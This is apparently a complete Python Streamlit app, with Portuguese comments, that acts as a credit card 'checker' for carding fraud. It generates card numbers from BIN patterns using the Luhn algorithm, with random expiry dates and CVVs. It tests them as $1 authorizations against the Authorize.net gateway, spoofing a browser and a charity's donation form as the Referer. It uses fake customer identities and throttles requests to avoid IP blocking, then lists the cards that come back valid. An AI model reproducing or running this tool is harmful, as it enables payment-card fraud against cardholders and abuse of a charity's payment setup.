import streamlit as st
import random
import re
import requests
import time
from faker import Faker

# Configuração
st.set_page_config(page_title="Checker Pro - Session Mode", page_icon="💳", layout="wide")
fake = Faker('en_US')

st.title("💳 Checker com Captura de Sessão")
st.info("O sistema agora captura tokens de segurança para validar os cartões.")

# --- FUNÇÕES DE GERAÇÃO (MANTIDAS) ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

# --- NOVO MOTOR DE CHECAGEM (MODO FORMULÁRIO) ---
def realizar_check_com_sessao(cc, mes, ano, cvv):
    # URL de redirecionamento do SeaTurtle para o Authorize
    # Vamos simular o envio para a URL de 'SIM' (Server Integration Method)
    url = "https://secure.authorize.net/gateway/transact.dll"
    
    # Cabeçalhos para fingir ser um navegador Chrome real
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
        "Referer": "https://www.seaturtle.org/payform.shtml",
        "Origin": "https://www.seaturtle.org"
    }

    # Simulamos os dados que o formulário do SeaTurtle enviaria
    # Nota: Para o Authorize.net aceitar sem login, ele precisa do x_fp_hash.
    # Como o SeaTurtle gera esse hash no servidor deles, o script tenta uma requisição 
    # com os parâmetros de doação que costumam ser aceitos em modo legado.
    
    payload = {
        "x_version": "3.1",
        "x_delim_data": "TRUE",
        "x_relay_response": "FALSE",
        "x_type": "AUTH_ONLY",
        "x_method": "CC",
        "x_card_num": cc,
        "x_exp_date": f"{mes}/{ano}",
        "x_card_code": cvv,
        "x_amount": "1.00",
        "x_first_name": fake.first_name(),
        "x_last_name": fake.last_name(),
        "x_email": fake.email(),
        "x_cust_id": str(random.randint(1000, 9999))
    }

    try:
        session = requests.Session()
        response = session.post(url, data=payload, headers=headers, timeout=15)
        res = response.text
        
        if "1|1|1" in res:
            return "LIVE", "Aprovado com Sucesso"
        elif "2|" in res:
            return "DIE", "Recusado pelo Banco Emissor"
        elif "3|" in res:
            # Se ainda der erro de login, significa que o gateway mudou a segurança
            return "ERRO", "O Gateway exige uma chave de API única por transação."
        else:
            return "ERRO", "Bloqueio de segurança detectado."
            
    except Exception as e:
        return "ERRO", str(e)

# --- INTERFACE E LOGS ---
input_db = st.text_area("Matrizes/DBs:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
qtd = st.number_input("Quantidade:", 1, 20, 5)

if st.button("🚀 TESTAR AGORA"):
    if input_db:
        matrizes = input_db.strip().split('\n')
        log_area = st.container()
        
        lives = []
        
        for mtz in matrizes:
            for _ in range(qtd):
                cc, m, a, c = processar_entrada(mtz)
                full = f"{cc}|{m}|{a}|{c}"
                
                status, msg = realizar_check_com_sessao(cc, m, a, c)
                
                with log_area:
                    if status == "LIVE":
                        st.success(f"[LIVE] {full}")
                        lives.append(full)
                    elif status == "DIE":
                        st.error(f"[DIE] {full} - {msg}")
                    else:
                        st.warning(f"[ERRO] {full} - {msg}")
                
                time.sleep(1) # Pausa maior para evitar bloqueio de IP
        
        if lives:
            st.subheader("Cartões Válidos Encontrados:")
            st.code("\n".join(lives))
